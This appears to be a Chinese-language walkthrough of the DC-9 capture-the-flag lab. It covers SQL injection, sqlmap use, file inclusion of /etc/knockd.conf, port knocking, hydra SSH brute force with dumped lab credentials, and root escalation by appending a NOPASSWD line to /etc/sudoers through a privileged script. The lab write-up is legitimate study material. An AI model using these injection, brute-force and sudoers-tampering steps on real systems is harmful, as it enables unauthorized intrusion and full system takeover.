# DC9靶场

sql注入，**knocked服务，文件包含**

[7/15](https://www.yuque.com/threed33/titpx1/nsk39d79ek2p7m8c "7/15")[Sql知识](https://www.yuque.com/threed33/titpx1/fy6epyq8hfk4ri3a "Sql知识")[sqlmap](https://www.yuque.com/threed33/titpx1/nw2l4ty6rslsiobs "sqlmap")

ip`192.168.164.166`

端口

![](../../assets/1784874825468-504f4b73-bf20-41c7-884-c1ca7c92.png)

网页有搜索和登录，17个id账户

手动测试sql注入

`'#`#闭合 and 1=1,and 1=2

order by判断列数，6列，union select，~拼接

`Mary' and 1=1#`

sqlmap --form sqlmap -r

登录admin后**文件包含**?file

ssh防火墙**过滤**，可能**使用knockd服务**对端口进行过滤

设置敲门暗号顺序，敲门成功后才执行，反着敲门就关闭

包含这个服务的配置文件 `**/etc/knockd.conf**`

用nc访问对应端口号，有时间限制，访问三个端口后ssh打开

hydra爆破之前的账户密码

登录界面抓包

提权，`./test.py`

![](../../assets/1784878911763-0e7ce2d1-65bc-42fa-94a-214cd812.png)

![](../../assets/1784878927355-952d95f2-f33b-4063-82c-c9f1271e.png)

![](../../assets/1784879161292-18b88c93-9e45-402b-85c-3d4c9e83.png)

`admin` `transorbital1`

![](../../assets/1784879841871-6538b43d-e8ec-4186-8a2-e42955c0.png)

```
+-----------+---------------+
| username  | password      |
+-----------+---------------+
| marym     | 3kfs86sfd     |
| julied    | 468sfdfsd2    |
| fredf     | 4sfd87sfd1    |
| barneyr   | RocksOff      |
| tomc      | TC&TheBoyz    |
| jerrym    | B8m#48sd      |
| wilmaf    | Pebbles       |
| bettyr    | BamBam01      |
| chandlerb | UrAG0D!       |
| joeyt     | Passw0rd      |
| rachelg   | yN72#dsd      |
| rossg     | ILoveRachel   |
| monicag   | 3248dsds7s    |
| phoebeb   | smellycats    |
| scoots    | YR3BVxxxw87   |
| janitor   | Ilovepeepee   |
| janitor2  | Hawaii-Five-0 |
+-----------+---------------+
```

```
marym
julied
fredf
barneyr
tomc
jerrym
wilmaf
bettyr
chandlerb
joeyt
rachelg
rossg
monicag
phoebeb
scoots
janitor
janitor2
```

```
3kfs86sfd
468sfdfsd2
4sfd87sfd1
RocksOff
TC&TheBoyz
B8m#48sd
Pebbles
BamBam01
UrAG0D!
Passw0rd 
yN72#dsd
ILoveRachel
3248dsds7s
smellycats
YR3BVxxxw87
Ilovepeepee
Hawaii-Five-0
```

![](../../assets/1784880615150-a4a8d152-c4fd-4800-b66-44584b61.png)

```
[22][ssh] host: 192.168.164.166   login: chandlerb   password: UrAG0D!
[22][ssh] host: 192.168.164.166   login: janitor   password: Ilovepeepee
```

爆出来好像少一个？

不知道为什么，这两个都登录不进去，用joeyt用户登录进去ssh

su切换到janitor，下有隐藏文件普京的秘密

```
BamBam01
Passw0rd
smellycats
P0Lic#10-4
B4-Tru3-001
4uGU5T-NiGHts
```

将这部分内容加入密码字典pass.txt之后再次进行爆破，发现多出来一个可登陆账户fredf

![](../../assets/1784883225347-c9a07a62-ddf7-4c25-967-60d46508.png)

`find / -name "test.py" 2>/dev/null`

`/opt/devstuff/test.py`

```
#!/usr/bin/python

import sys

if len (sys.argv) != 3 :
    print ("Usage: python test.py read append")
    sys.exit (1)

else :
    f = open(sys.argv[1], "r")
    output = (f.read())

    f = open(sys.argv[2], "a")
    f.write(output)
    f.close()
```

写入sudoers文件提权

```
echo "fredf ALL=(root) NOPASSWD:ALL" >/tmp/sudo.txt
sudo ./test /tmp/sudo.txt /etc/sudoers
sudo su root
```

![](../../assets/1784884513863-dab655d4-6fee-4ab5-8d1-823a00d9.png)
